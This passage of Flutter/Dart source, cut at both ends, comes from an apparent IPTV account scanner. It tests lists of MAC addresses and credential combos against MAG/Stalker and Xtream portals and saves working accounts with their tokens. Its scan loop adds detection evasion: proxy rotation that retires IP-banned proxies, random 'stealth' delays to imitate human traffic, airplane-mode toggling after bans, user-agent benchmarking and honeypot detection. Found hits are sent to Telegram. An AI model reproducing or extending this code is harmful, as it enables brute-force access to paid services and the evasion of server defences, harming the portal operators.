                        activeThumbColor: Colors.orangeAccent,
                        onChanged: (v) {
                          setDialogState(() => NotificationService.windowsToastEnabled = v);
                          _saveSoundPrefs();
                        },
                      ),
                    // v6.9.79 — Rappels d'expiration des hits (J-7 / J-1)
                    SwitchListTile(
                      contentPadding: EdgeInsets.zero,
                      title: Text(t('dash_expiry_notif'), style: const TextStyle(color: Colors.white)),
                      subtitle: Text(t('dash_expiry_notif_sub'), style: const TextStyle(color: Colors.white38, fontSize: 11)),
                      value: _expiryNotifEnabled,
                      activeThumbColor: Colors.amberAccent,
                      onChanged: (v) {
                        setDialogState(() => _expiryNotifEnabled = v);
                        setState(() => _expiryNotifEnabled = v);
                        _saveSoundPrefs();
                      },
                    ),
                    // Volume slider
                    if (_soundEnabled) ...[
                      Row(children: [
                        const Icon(Icons.volume_down, color: Colors.white38, size: 16),
                        Expanded(
                          child: Slider(
                            value: _soundVolume,
                            min: 0,
                            max: 1,
                            divisions: 10,
                            activeColor: Colors.cyanAccent,
                            inactiveColor: Colors.white12,
                            onChanged: (v) {
                              setDialogState(() => _soundVolume = v);
                              setState(() => _soundVolume = v);
                            },
                            onChangeEnd: (_) => _saveSoundPrefs(),
                          ),
                        ),
                        const Icon(Icons.volume_up, color: Colors.white54, size: 16),
                        const SizedBox(width: 4),
                        Text('${(_soundVolume * 100).round()}%',
                            style: const TextStyle(color: Colors.cyanAccent, fontSize: 11)),
                      ]),
                    ],
                    const Divider(color: Colors.white24),
                    // Cooldown anti-ban
                    Text(t('dash_airplane_cooldown'), style: const TextStyle(color: Colors.grey, fontSize: 11)),
                    Slider(
                      value: _airplaneCooldownSec.toDouble(),
                      min: 10,
                      max: 300,
                      divisions: 29,
                      activeColor: Colors.orangeAccent,
                      inactiveColor: Colors.white12,
                      label: '${_airplaneCooldownSec}s',
                      onChanged: (v) {
                        setDialogState(() => _airplaneCooldownSec = v.round());
                        setState(() => _airplaneCooldownSec = v.round());
                      },
                      onChangeEnd: (_) => _saveSoundPrefs(),
                    ),
                    Text(t('dash_ban_threshold'), style: const TextStyle(color: Colors.grey, fontSize: 11)),
                    Slider(
                      value: _banThresholdBeforeToggle.toDouble(),
                      min: 1,
                      max: 20,
                      divisions: 19,
                      activeColor: Colors.redAccent,
                      inactiveColor: Colors.white12,
                      label: '$_banThresholdBeforeToggle',
                      onChanged: (v) {
                        setDialogState(() => _banThresholdBeforeToggle = v.round());
                        setState(() => _banThresholdBeforeToggle = v.round());
                      },
                      onChangeEnd: (_) => _saveSoundPrefs(),
                    ),
                    const Divider(color: Colors.white24),
                    Text(t('dash_sound_active'), style: const TextStyle(color: Colors.grey, fontSize: 11)),
                    Text(activeName, style: const TextStyle(color: Colors.yellow, fontWeight: FontWeight.bold, fontSize: 12), overflow: TextOverflow.ellipsis),
                    const SizedBox(height: 12),
                    // ── Preset grid ─────────────────────────────────────────
                    Text(t('dash_built_in_sounds'), style: const TextStyle(color: Colors.grey, fontSize: 11)),
                    const SizedBox(height: 6),
                    Wrap(
                      spacing: 6,
                      runSpacing: 6,
                      children: [
                        // Défaut
                        _buildSoundPresetBtn(
                          '🔔 Défaut', 'Défaut', null,
                          _presetSoundName == null && _customSoundPath == null,
                          setDialogState,
                        ),
                        ..._kSoundPresets.map((p) {
                          final extPath = '$_soundsDirPath/${p['file']}';
                          final exists = File(extPath).existsSync();
                          final isActive = _presetSoundName == p['name'] && _customSoundPath == null;
                          return _buildSoundPresetBtn(
                            '${p['emoji']} ${p['name']}', p['name']!, extPath,
                            isActive, setDialogState, available: exists,
                          );
                        }),
                      ],
                    ),
                    const SizedBox(height: 4),
                    Text(
                      'Placez vos fichiers .mp3 dans :\n$_soundsDirPath',
                      style: const TextStyle(color: Colors.white38, fontSize: 10),
                    ),
                    const SizedBox(height: 10),
                    const Divider(color: Colors.white24),
                    // ── Fichier personnalisé ──────────────────────────────
                    OutlinedButton.icon(
                      icon: const Icon(Icons.folder_open, size: 18),
                      label: Text(t('choose_sound')),
                      style: OutlinedButton.styleFrom(minimumSize: const Size(double.infinity, 36)),
                      onPressed: () async {
                        final result = await FilePicker.platform.pickFiles(type: FileType.audio);
                        if (result != null && result.files.single.path != null) {
                          final p = result.files.single.path!;
                          setDialogState(() { _customSoundPath = p; _presetSoundName = null; });
                          setState(() { _customSoundPath = p; _presetSoundName = null; });
                          await _saveSoundPrefs();
                        }
                      },
                    ),
                    const SizedBox(height: 8),
                    Row(
                      children: [
                        Expanded(
                          child: TextButton.icon(
                            icon: const Icon(Icons.play_arrow, color: Colors.green, size: 18),
                            label: Text(t('test_sound'), style: const TextStyle(color: Colors.green)),
                            onPressed: _playHitSound,
                          ),
                        ),
                        Expanded(
                          child: TextButton.icon(
                            icon: const Icon(Icons.restore, color: Colors.orange, size: 18),
                            label: Text(t('default_sound'), style: const TextStyle(color: Colors.orange)),
                            onPressed: () {
                              setDialogState(() { _customSoundPath = null; _presetSoundName = null; });
                              setState(() { _customSoundPath = null; _presetSoundName = null; });
                              _saveSoundPrefs();
                            },
                          ),
                        ),
                      ],
                    ),
                  ],
                ),
                ),
              ),
              actions: [
                TextButton(
                  onPressed: () => Navigator.pop(dialogContext),
                  child: Text(t('skip')),
                ),
              ],
            );
          },
        );
      },
    );
  }

  Widget _buildSoundPresetBtn(
    String label, String name, String? path,
    bool isActive, StateSetter setDialogState, {bool available = true}
  ) {
    final color = isActive ? Colors.cyanAccent : (available ? Colors.white54 : Colors.white24);
    return GestureDetector(
      onTap: () async {
        if (path != null && !File(path).existsSync()) return;
        setDialogState(() {
          _presetSoundName = name == 'Défaut' ? null : name;
          _customSoundPath = null;
        });
        setState(() {
          _presetSoundName = name == 'Défaut' ? null : name;
          _customSoundPath = null;
        });
        await _saveSoundPrefs();
        _playHitSound();
      },
      child: Container(
        padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 6),
        decoration: BoxDecoration(
          color: isActive ? Colors.cyan.withValues(alpha: 0.15) : Colors.white.withValues(alpha: 0.04),
          borderRadius: BorderRadius.circular(8),
          border: Border.all(color: color.withValues(alpha: 0.5), width: isActive ? 1.2 : 0.5),
        ),
        child: Row(mainAxisSize: MainAxisSize.min, children: [
          Text(label, style: TextStyle(color: color, fontSize: 12)),
          if (!available && name != 'Défaut') ...[
            const SizedBox(width: 4),
            const Icon(Icons.download, color: Colors.white24, size: 11),
          ],
        ]),
      ),
    );
  }

  Future<void> _showTelegramDialog() async {
    await showDialog(
      context: context,
      builder: (dialogContext) {
        bool localEnabled = _telegramEnabled;
        return StatefulBuilder(
          builder: (dialogContext, setDialogState) {
            return AlertDialog(
              title: Text(t('telegram_optional')),
              content: SingleChildScrollView(
              child: Column(
                mainAxisSize: MainAxisSize.min,
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  SwitchListTile(
                    contentPadding: EdgeInsets.zero,
                    title: Text(t('telegram_optional')),
                    value: localEnabled,
                    onChanged: (v) => setDialogState(() => localEnabled = v),
                  ),
                  if (localEnabled) ...[
                    TextField(
                      controller: _tgTokenCtrl,
                      decoration: InputDecoration(labelText: t('bot_token'), border: const OutlineInputBorder()),
                    ),
                    const SizedBox(height: 8),
                    TextField(
                      controller: _tgChatCtrl,
                      keyboardType: TextInputType.text,
                      decoration: InputDecoration(labelText: t('chat_id'), border: const OutlineInputBorder()),
                    ),
                    const SizedBox(height: 8),
                    Text(t('telegram_hint'), style: const TextStyle(fontSize: 11, color: Colors.orange)),
                    TextButton.icon(
                      icon: const Icon(Icons.send, size: 16),
                      label: Text(t('test_telegram')),
                      onPressed: () async {
                        await widget.telegram.configure(_tgTokenCtrl.text, _tgChatCtrl.text);
                        final err = await widget.telegram.test();
                        if (mounted) setState(() => _telegramEnabled = widget.telegram.enabled);
                        if (dialogContext.mounted) {
                          ScaffoldMessenger.of(dialogContext).showSnackBar(
                            SnackBar(
                              backgroundColor: err == null ? Colors.green[800] : Colors.red[900],
                              duration: const Duration(seconds: 6),
                              content: Text(err ?? t('telegram_configured')),
                            ),
                          );
                        }
                      },
                    ),
                  ],
                ],
              ),
              ),
              actions: [
                TextButton(
                  onPressed: () => Navigator.pop(dialogContext),
                  child: Text(t('skip')),
                ),
                ElevatedButton(
                  onPressed: () async {
                    if (!localEnabled) {
                      widget.telegram.enabled = false;
                      if (mounted) setState(() => _telegramEnabled = false);
                      Navigator.pop(dialogContext);
                      return;
                    }
                    final ok = await widget.telegram.configure(_tgTokenCtrl.text, _tgChatCtrl.text);
                    if (mounted) setState(() => _telegramEnabled = ok);
                    if (dialogContext.mounted) Navigator.pop(dialogContext);
                    if (mounted) {
                      ScaffoldMessenger.of(context).showSnackBar(
                        SnackBar(
                          backgroundColor: ok ? Colors.green[800] : Colors.red[900],
                          duration: const Duration(seconds: 6),
                          content: Text(ok ? t('telegram_configured') : (widget.telegram.lastError ?? t('telegram_failed'))),
                        ),
                      );
                    }
                  },
                  child: Text(t('next')),
                ),
              ],
            );
          },
        );
      },
    );
  }

  Future<void> _analyzeServerInBackground() async {
    if (mounted) setState(() => _serverAnalyzing = true);
    try {
      final info = await ServerInfoService.analyze(widget.server);
      if (mounted) setState(() { _serverInfo = info; _serverAnalyzing = false; });
    } catch (_) {
      if (mounted) setState(() => _serverAnalyzing = false);
    }
  }

  void _stopScan() {
    setState(() { _isScanning = false; _isPaused = false; });
    try { WakelockPlus.disable(); } catch (_) {}
    unawaited(ScanForegroundService.stop());
    // On garde le checkpoint : l'utilisateur pourra reprendre plus tard.
  }

  void _resetScan() {
    unawaited(ScanCheckpointService.clear());
    setState(() {
      _isScanning = false;
      _isPaused = false;
      _tested = 0; _hits = 0; _expired = 0; _invalid = 0; _errors = 0;
      _consecutiveHits = 0; _isHoneypot = false; _bestUaLocked = false;
      _banCount = 0;
      _vpnEarlyWindow = 0; _vpnEarlyBans = 0; _vpnEarlyPositiveSeen = false; _showVpnBanner = false;
      _foundHits.clear(); _liveLogs.clear(); _testedCombos.clear();
      _last100.clear(); _cpmHistory.clear(); _cpm = 0;
      _slotCounter = 0;
      _botSlots = List.generate(widget.threads, (i) => {'combo': '', 'status': 'IDLE', 'started': DateTime.now(), 'code': ''});
      _startTime = DateTime.now();
    });
    Future.delayed(const Duration(milliseconds: 200), _startScanWithThreads);
  }

  Future<void> _startScanWithThreads() async {
    if (Platform.isAndroid && !await Permission.manageExternalStorage.isGranted) {
      await Permission.manageExternalStorage.request();
      await Future.delayed(const Duration(seconds: 1));
    }

    setState(() => _isScanning = true);
    try { WakelockPlus.enable(); } catch (_) {} // empêche la veille CPU pendant le scan
    unawaited(ScanForegroundService.start(
      title: 'Scan ${widget.server}',
      body: 'Shamma continue en arrière-plan',
    ));

    // prioritizeCombos en isolate : évite le freeze UI sur 1M+ combos
    var orderedCombos = await compute(ScannerService.prioritizeCombos, widget.combos);
    // Apprentissage MAC : remonter en tête les combos dont le préfixe a déjà
    // donné un hit sur ce serveur (comme le multi-scan).
    orderedCombos = await MacLearningService.prioritizeCombos(orderedCombos);
    int total = orderedCombos.length;
    _firstCombo = orderedCombos.isNotEmpty ? orderedCombos.first : '';
    _lastCombo = orderedCombos.isNotEmpty ? orderedCombos.last : '';

    // Checkpoint : propose de reprendre si un scan identique a été interrompu
    int startIndex = 0;
    final cp = await ScanCheckpointService.loadMatching(
      server: widget.server,
      serverType: widget.serverType,
      totalCombos: total,
      firstCombo: _firstCombo,
      lastCombo: _lastCombo,
    );
    if (cp != null && mounted) {
      final resume = await _askResume(cp);
      if (resume) {
        startIndex = cp.nextIndex;
        setState(() {
          _tested = cp.tested;
          _hits = cp.hits;
        });
      } else {
        await ScanCheckpointService.clear();
      }
    }

    // Benchmark UA : sur portail MAG, trouve le UA le plus "accepté" avant le gros scan
    if (widget.serverType == 'mag' && widget.forcedUaName == null && startIndex == 0) {
      setState(() => _benchmarking = true);
      try {
        final bench = await UaBenchmarkService.benchmark(
          scanner: _scanner,
          server: widget.server,
          serverType: widget.serverType,
          sampleMacs: orderedCombos.take(6).toList(),
        );
        if (bench.hasWinner) _autoForcedUa = bench.bestUa;
      } catch (_) {}
      if (mounted) setState(() => _benchmarking = false);
    }

    _lastActivityMs = DateTime.now().millisecondsSinceEpoch;
    // Notif initiale immédiate (sinon Android peut tuer l'app avant la 1re mise à jour)
    NotificationService.updateScanProgress(tested: 0, total: total, hits: 0, cpm: 0);

    ScannerService.resetAutoThrottle();
    final executor = Executor(concurrency: widget.threads);

    final timer = Stream.periodic(const Duration(seconds: 1)).listen((_) async {
      if (mounted && _isScanning) {
        final elapsed = DateTime.now().difference(_startTime).inSeconds;
        if (elapsed > 0) {
          final cpm = ((_tested / elapsed) * 60).round();
          setState(() {
            _cpm = cpm;
            _cpmHistory.add(cpm);
            if (_cpmHistory.length > 60) _cpmHistory.removeAt(0);
          });
        }
        // Cap thermique : lire la température batterie toutes les 10 s.
        if (ScannerService.thermalCapEnabled && elapsed % 10 == 0) {
          _readBatteryTemp();
        }

        // Auto-throttle anti-512 : refléter l'état + notifier au 1er déclenchement.
        final thr = ScannerService.autoThrottleDelayMs;
        if (thr != _autoThrottleMs) setState(() => _autoThrottleMs = thr);
        if (thr > 0 && !_autoThrottleActive) {
          _autoThrottleActive = true;
          ScaffoldMessenger.of(context).showSnackBar(SnackBar(
            content: Text('⏳ Auto-throttle : le serveur sature (512) — ralentissement auto (+${thr}ms)'),
            backgroundColor: Colors.orange.shade800,
            duration: const Duration(seconds: 3),
          ));
        } else if (thr == 0 && _autoThrottleActive) {
          _autoThrottleActive = false;
        }

        // Pause silence : >30s sans aucune réponse réseau = perte connexion
        final silenceMs = DateTime.now().millisecondsSinceEpoch - _lastActivityMs;
        if (silenceMs > _silenceThresholdMs && !_isPaused && !_autoPaused) {
          setState(() { _isPaused = true; _autoPaused = true; });
          ScaffoldMessenger.of(context).showSnackBar(SnackBar(
            content: Text(t('db_pause_auto').replaceAll('%1\$s', '${(silenceMs / 1000).round()}')),
            backgroundColor: Colors.orange.shade800,
            duration: const Duration(seconds: 4),
          ));
        } else if (silenceMs < 5000 && _autoPaused && _isPaused) {
          // Reprise auto dès que des réponses arrivent
          setState(() { _isPaused = false; _autoPaused = false; });
        }
      }
    });

    for (int i = startIndex; i < total; i++) {
      final combo = orderedCombos[i];
      // Save checkpoint périodique
      if (i > 0 && i % _checkpointSaveEvery == 0) {
        unawaited(ScanCheckpointService.save(
          server: widget.server, serverType: widget.serverType,
          totalCombos: total, firstCombo: _firstCombo, lastCombo: _lastCombo,
          nextIndex: i, hits: _hits, tested: _tested,
          startedMs: _startTime.millisecondsSinceEpoch,
        ));
      }
      
      executor.scheduleTask(() async {
        if (!mounted || _isHoneypot || !_isScanning) return;

        // Garantit qu'un combo ne compte QU'UNE SEULE FOIS dans _tested, même
        // si plusieurs branches (try + retry + catch) tentent de l'incrémenter.
        // Fix v6.7.70 : 25500 au lieu de 16282 observé = double comptage sur
        // retry proxy. markTested() verrouille l'incrément après le 1er appel.
        bool _localCounted = false;
        void markTested() {
          if (_localCounted) return;
          _localCounted = true;
          _tested++;
        }

        // Pause : attente active jusqu'à reprise ou arrêt
        // Aussi suspendu quand un PlayerScreen est ouvert (priorité réseau au flux)
        while ((_isPaused || ScannerService.playerActive) && _isScanning) {
          await Future.delayed(const Duration(milliseconds: 300));
        }
        if (!mounted || !_isScanning) return;

        // Stealth Mode : délai aléatoire pour imiter un trafic humain (jitter)
        if (ScannerService.stealthMode) {
          final minMs = ScannerService.stealthDelayMinMs;
          final maxMs = ScannerService.stealthDelayMaxMs;
          final jitter = minMs + Random().nextInt((maxMs - minMs).clamp(1, 60000));
          await Future.delayed(Duration(milliseconds: jitter));
          if (!mounted || !_isScanning) return;
        }

        // Auto-throttle anti-512 : si le serveur sature (anti-flood Stalker),
        // on ralentit en injectant un délai adaptatif avant la requête.
        final throttleMs = ScannerService.autoThrottleDelayMs;
        if (throttleMs > 0) {
          await Future.delayed(Duration(milliseconds: throttleMs));
          if (!mounted || !_isScanning) return;
        }

        // Délai inter-MAC configurable (pause fixe entre chaque MAC).
        if (ScannerService.interMacDelayMs > 0) {
          await Future.delayed(Duration(milliseconds: ScannerService.interMacDelayMs));
          if (!mounted || !_isScanning) return;
        }

        // Cap thermique : ralentit si l'appareil chauffe (anti-surchauffe).
        if (ScannerService.thermalCooldownMs > 0) {
          await Future.delayed(Duration(milliseconds: ScannerService.thermalCooldownMs));
          if (!mounted || !_isScanning) return;
        }

        // Dédup temps réel : combo déjà testé → skip SANS incrémenter
        // (avant : on incrémentait _tested++ ce qui gonflait le compteur
        // quand le fichier combo avait des doublons ou qu'une passe retest)
        final normCombo = combo.trim().toLowerCase();
        if (_testedCombos.contains(normCombo)) {
          _lastActivityMs = DateTime.now().millisecondsSinceEpoch;
          return;
        }
        _testedCombos.add(normCombo);

        // Slot bot actif
        final slot = _slotCounter % widget.threads;
        _slotCounter++;
        if (mounted) setState(() => _botSlots[slot] = {'combo': combo, 'status': 'SCAN', 'started': DateTime.now(), 'code': ''});

        Map<String, String>? proxyMap = widget.useProxies ? widget.proxyManager.getProxy() : null;

        try {
          var res = await _scanner.checkAccount(widget.server, combo, widget.serverType, proxyMap, portalEndpoint: widget.portalEndpoint, forcedUaName: widget.forcedUaName ?? _autoForcedUa)
              .timeout(_macTimeout, onTimeout: () => {'valid': false, 'reason': 'timeout_global', 'responseCode': 'T/O'});

          // Retry sur T/O si macRetryCount > 1
          if (res['reason'] == 'timeout_global' && ScannerService.macRetryCount > 1) {
            final retryProxy = widget.useProxies ? widget.proxyManager.getProxy() : proxyMap;
            try {
              res = await _scanner.checkAccount(widget.server, combo, widget.serverType, retryProxy, portalEndpoint: widget.portalEndpoint, forcedUaName: widget.forcedUaName)
                  .timeout(_macTimeout, onTimeout: () => {'valid': false, 'reason': 'timeout_global', 'responseCode': 'T/O'});
            } catch (_) {}
          }

          // Proxy a répondu : succès SEULEMENT si ce n'est pas un blocage
          // WAF / ban d'IP. Un WAF ou BAN_IP veut dire que l'IP du proxy est
          // grillée (Cloudflare, firewall) — la récompenser (reportSuccess
          // remet les échecs à zéro) la ferait réutiliser en boucle → WAF à
          // répétition. On la pénalise pour qu'elle soit mise en cooldown puis
          // blacklistée après quelques échecs, et qu'un proxy frais prenne le relais.
          if (widget.useProxies && proxyMap != null) {
            final _rc = (res['responseCode'] ?? '').toString();
            final _px = proxyMap['http'] ?? '';
            if (_rc == 'WAF' || _rc == 'BAN_IP') {
              // IP du proxy grillée sur ce serveur → pénaliser (cooldown/blacklist).
              widget.proxyManager.reportFailure(_px);
            } else if (_rc.startsWith('429') || _rc.startsWith('503') || _rc.startsWith('430')) {
              // Rate-limit (y compris 430 = throttle/anti-bot non standard) :
              // cooldown du proxy, AUCUNE récompense — le serveur nous freine.
              widget.proxyManager.reportRateLimit(_px);
            } else if (_rc.startsWith('CF-')) {
              // Erreur Cloudflare origine/DNS (1000...) = serveur mort, PAS la
              // faute du proxy → ni bonus ni malus (neutre).
            } else if (res['valid'] == true || _rc.startsWith('200')) {
              // Vrai handshake 200 ou HIT = proxy productif → gros bonus pour
              // qu'il remonte en tête de rotation.
              widget.proxyManager.reportSuccess(_px, weight: 3);
            } else {
              // A répondu (404 chemin absent, challenge...) : petit bonus, on le
              // garde en vie mais sans le prioriser comme un vrai 200.
              widget.proxyManager.reportSuccess(_px, weight: 1);
            }
          }

          _lastActivityMs = DateTime.now().millisecondsSinceEpoch;
          // Signal anti-flood : alimente l'auto-throttle. Un hit n'est JAMAIS
          // un flood ; le 512 n'est compté que s'il n'a rien produit. Sur les
          // portails où 512/404 défilent avec des hits, le scan reste rapide.
          final _isHit = res['valid'] == true;
          ScannerService.recordThrottleSignal(
              !_isHit && (res['responseCode'] ?? '').toString().startsWith('512'),
              isHit: _isHit);
          if (mounted) {
            setState(() {
              markTested();
              String code = res['responseCode'] ?? '?';
              _vpnStreakUpdate(isHit: res['valid'] == true, code: code);
              // (Le rate-limit proxy 429/503/430 est géré plus haut, hors setState.)

              final resCode = (res['responseCode'] ?? res['http_chain'] ?? '').toString();
              _botSlots[slot] = {'combo': combo, 'status': res['valid'] == true ? 'HIT' : 'DONE', 'started': _botSlots[slot]['started'], 'code': resCode};

              // Mise à jour code HTTP + version portail + MAC testé pour INFO SERVEUR
              _lastTestedMac = combo;
              if (resCode.isNotEmpty) _lastHttpCode = resCode;
              final pv = (res['portal_version'] ?? '').toString();
              if (pv.isNotEmpty) _detectedPortalVersion = pv;
              final pn = (res['panel_name'] ?? '').toString();
              if (pn.isNotEmpty) _detectedPanelName = pn;

              if (res['valid'] == true) {
                // Capturer le token MAG du hit pour l'afficher dans le CONFIG
                final tok = res['token']?.toString() ?? '';
                if (tok.isNotEmpty) _currentMagToken = tok;
                // Chemin réel du endpoint (ex: /portal.php)
                final hostUrl = res['host']?.toString() ?? '';
                if (hostUrl.isNotEmpty) {
                  final path = Uri.tryParse(hostUrl)?.path ?? '';
                  if (path.isNotEmpty && path != '/') _detectedEndpointPath = path;
                }
                _hits++;
                _consecutiveHits++;
                // Verrouille le UA gagnant pour ce serveur (persisté) dès le 1er
                // hit — même sans être passé par l'écran de vérification source,
                // et même sur un portail difficile où le benchmark n'a rien trouvé.
                if (!_bestUaLocked && widget.forcedUaName == null) {
                  final uaWon = res['method_used']?.toString() ?? '';
                  final key = ScannerService.serverKey(res['host']?.toString() ?? widget.server);
                  if (uaWon.isNotEmpty && key.isNotEmpty) {
                    _bestUaLocked = true;
                    ScannerService.saveBestUa(key, uaWon);
                  }
                }
                // Apprentissage MAC : mémoriser le préfixe du MAC qui a hit pour
                // ce serveur (prioritise les voisins au prochain scan). En scan
                // simple ce câblage manquait — seul le multi-scan l'avait.
                final macHit = (res['mac'] ?? '').toString();
                if (res['type'] == 'mag' && macHit.isNotEmpty) {
                  _lastHitMac = macHit;
                  MacLearningService.recordHit(widget.server, macHit)
                      .then((_) => _refreshWinningPrefixes());
                }
                _last100.add(true);
                if (_last100.length > 100) _last100.removeAt(0);
                // MAG portals often don't expose expiry → 'Inconnu' is legitimate, always save.
                // Xtream never returns 'Inconnu' (uses 'Unlimited' or a real date).
                _foundHits.add(res);
                _saveHitToDisk(res, hitNumber: _foundHits.length);
                _saveMiniHitToDisk(res, hitNumber: _foundHits.length);
                _persistHit(res);
                unawaited(AccountLibraryService.add(SavedAccount.fromHit(res))
                    .then((added) { if (added && mounted) setState(() => _libCount++); }));
                widget.telegram.notifyHit(res);
                _playHitSound();
                _pushLog(combo, code, 'hit');
                NotificationService.notifyHit(
                  credential: res['type'] == 'mag' ? (res['mac'] ?? combo) : combo,
                  server: widget.server,
                  type: res['type'] ?? widget.serverType,
                  expire: res['exp']?.toString() ?? '?',
                );

                // Honeypot : 50 hits consécutifs OU ratio > 80% sur 50+ derniers
                if (_consecutiveHits >= 50) {
                  _isHoneypot = true;
                  _pushLog('HONEYPOT DÉTECTÉ', '50+ hits consécutifs', 'honeypot');
                  _isScanning = false;
                } else if (_last100.length >= 50) {
                  final ratio = _last100.where((b) => b).length / _last100.length;
                  if (ratio > 0.80) {
                    _isHoneypot = true;
                    _pushLog('HONEYPOT RATIO', '${(ratio * 100).round()}% sur ${_last100.length}', 'honeypot');
                    _isScanning = false;
                  }
                }
              } else {
                _consecutiveHits = 0;
                _last100.add(false);
                if (_last100.length > 100) _last100.removeAt(0);
                if (res['reason'] == 'timeout_global') {
                  _errors++;
                  _pushLog(combo, 'T/O', 'timeout');
                } else if (res['reason'] == 'expired' || res['reason'] == 'expires_soon') {
                  _expired++;
                  _pushLog(combo, code, 'expired');
                } else if (code == 'BAN_IP') {
                  _invalid++;
                  _banCount++;
                  _pushLog(combo, code, 'ban_ip');
                  _triggerAirplaneMode();
                } else if (code == 'BAN_MAC') {
                  _invalid++;
                  _pushLog(combo, code, 'ban_mac');
                } else {
                  _invalid++;
                  _pushLog(combo, code, 'invalid');
                }
                if (_tested % 25 == 0) {
                  NotificationService.updateScanProgress(
                    tested: _tested, total: total,
                    hits: _hits, cpm: _cpm,
                  );
                }
              }
            });
          }
        } catch (e) {
          // Signaler l'échec réseau et tenter un retry avec un proxy différent
          if (widget.useProxies && proxyMap != null) {
            widget.proxyManager.reportFailure(proxyMap['http'] ?? '');
            final retryProxy = widget.proxyManager.getProxy();
            if (retryProxy != null) {
              try {
                final res2 = await _scanner.checkAccount(widget.server, combo, widget.serverType, retryProxy, portalEndpoint: widget.portalEndpoint, forcedUaName: widget.forcedUaName ?? _autoForcedUa)
                    .timeout(_macTimeout, onTimeout: () => {'valid': false, 'reason': 'timeout_global', 'responseCode': 'T/O'});
                if (mounted) setState(() {
                  markTested();
                  if (res2['valid'] == true) {
                    _hits++; _consecutiveHits++;
                    _foundHits.add(res2); _saveHitToDisk(res2, hitNumber: _foundHits.length);
                    _saveMiniHitToDisk(res2, hitNumber: _foundHits.length);
                    unawaited(AccountLibraryService.add(SavedAccount.fromHit(res2))
                        .then((added) { if (added && mounted) setState(() => _libCount++); }));
                    widget.telegram.notifyHit(res2); _playHitSound();
                    _pushLog(combo, res2['responseCode'] ?? '?', 'hit');
                  } else {
                    _consecutiveHits = 0;
                    if (res2['reason'] == 'expired' || res2['reason'] == 'expires_soon') {
                      _expired++; _pushLog(combo, res2['responseCode'] ?? '?', 'expired');
                    } else {
                      _invalid++; _pushLog(combo, res2['responseCode'] ?? '?', 'invalid');
                    }
                  }
                });
                return;
              } catch (_) {}
            }
          }
          _lastActivityMs = DateTime.now().millisecondsSinceEpoch;
          if (mounted) setState(() { markTested(); _errors++; _pushLog(combo, t('log_error'), 'error'); });
        }
      });
    }

    await executor.join(withWaiting: true);
    timer.cancel();
    try { WakelockPlus.disable(); } catch (_) {} // relâche le CPU une fois le scan terminé
    unawaited(ScanForegroundService.stop());
    if (mounted) setState(() => _isScanning = false);
    await ScanCheckpointService.clear();
    NotificationService.notifyScanDone(hits: _hits, tested: _tested, server: widget.server);
  }

  Future<bool> _askResume(ScanCheckpoint cp) async {
    final pct = (cp.progress * 100).toStringAsFixed(1);
    final result = await showDialog<bool>(
      context: context,
      barrierDismissible: false,
      builder: (_) => AlertDialog(
        backgroundColor: const Color(0xFF0D1A2A),
        title: Text(t('db_resume_scan_q'), style: const TextStyle(color: Colors.cyanAccent)),
        content: Text(
          'Un scan identique a été interrompu à $pct % '
          '(${cp.tested} testés, ${cp.hits} hits).\n\nReprendre d\'où ça s\'est arrêté ?',
          style: const TextStyle(color: Colors.white),
        ),
        actions: [
          TextButton(onPressed: () => Navigator.pop(context, false),
            child: Text(t('db_resume_all'), style: const TextStyle(color: Colors.white54))),
          TextButton(onPressed: () => Navigator.pop(context, true),
            child: Text(t('db_resume'), style: const TextStyle(color: Colors.cyanAccent, fontWeight: FontWeight.bold))),
        ],
      ),
    );
    return result ?? false;
  }

  /// Relance la vérification d'expiry pour tous les hits MAG avec exp == "Inconnu".
  Future<void> _recheckAllExpiry() async {
    if (_checkExpiryRunning) return;
    final inconnus = _foundHits
        .where((h) => h['type'] == 'mag' && (h['exp'] == 'Inconnu' || h['exp'] == null || h['exp'] == ''))
        .toList();
    if (inconnus.isEmpty) return;
    if (!mounted) return;
    setState(() => _checkExpiryRunning = true);
    int updated = 0;
    for (final hit in inconnus) {
      if (!mounted) break;
      final hostEndpoint = hit['host']?.toString() ?? '';
      final mac = hit['mac']?.toString() ?? '';
      final token = hit['token']?.toString() ?? '';
      if (hostEndpoint.isEmpty || mac.isEmpty) continue;
      try {
        final newExp = await _scanner.recheckExpiry(hostEndpoint, mac, token, null);
        if (newExp != null && newExp != 'Inconnu' && mounted) {
          setState(() {
            hit['exp'] = newExp;
            updated++;
          });
        }
      } catch (_) {}
    }
    if (mounted) {
      setState(() => _checkExpiryRunning = false);
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text(t('db_check_expiry').replaceAll('%1\$s', '$updated').replaceAll('%2\$s', '${inconnus.length}')), duration: const Duration(seconds: 3)),
      );
    }
  }

  // v6.9.57 — Dernier code reçu du serveur (mis à jour à chaque essai),
  // pour que le panneau CIBLE affiche le code en temps réel pendant le scan
  // au lieu du code fixe de l'analyse initiale.
  String _lastScanCode = '';

  void _pushLog(String combo, String code, String type) {
    _liveLogs.insert(0, {
      'combo': combo, 'code': code, 'type': type,
      'ts': DateTime.now().millisecondsSinceEpoch,
    });
    if (_liveLogs.length > 300) _liveLogs.removeLast();
    if (code.isNotEmpty) _lastScanCode = code.toUpperCase();
    if (_logAutoScroll) {
      WidgetsBinding.instance.addPostFrameCallback((_) {
        if (_logScrollCtrl.hasClients) _logScrollCtrl.jumpTo(0);
      });
    }
  }

  // v6.9.66 — Recharge les préfixes MAC gagnants appris pour ce serveur.
  Future<void> _refreshWinningPrefixes() async {
    final p = await MacLearningService.getPriorityPrefixes(widget.server, maxPrefixes: 4);
    if (mounted) setState(() => _winningPrefixes = p);
  }

  /// OUI (3 premiers octets) d'un MAC, pour le panneau MACS & COMBOS.
  String _macOui(String mac) {
    final m = mac.trim();
    return m.length >= 8 ? m.substring(0, 8) : m;
  }

  /// v6.9.66 — Segments de la barre de santé live (100 derniers codes).
  /// Retourne une liste (couleur, part 0-1, libellé, %) pour un affichage
  /// empilé toujours visible, sans ouvrir le popup Diagnostic.
  List<(Color, double, String, int)> _liveHealthSegments() {
    final recent = _liveLogs.take(100).toList();
    final total = recent.length;
    if (total == 0) return [];
    int hits = 0, amber = 0, red = 0, violet = 0, other = 0;
    for (final log in recent) {
      final code = (log['code']?.toString() ?? '').toUpperCase();
      if (log['type'] == 'hit' || code == 'HIT' || code.startsWith('20')) { hits++; continue; }
      if (code == 'T/O' || code == 'FAIL' || code.startsWith('BAN')) { red++; continue; }
      if (code.startsWith('429') || code.startsWith('503') || code.startsWith('502')
          || code.startsWith('520') || code.startsWith('5')) { violet++; continue; }
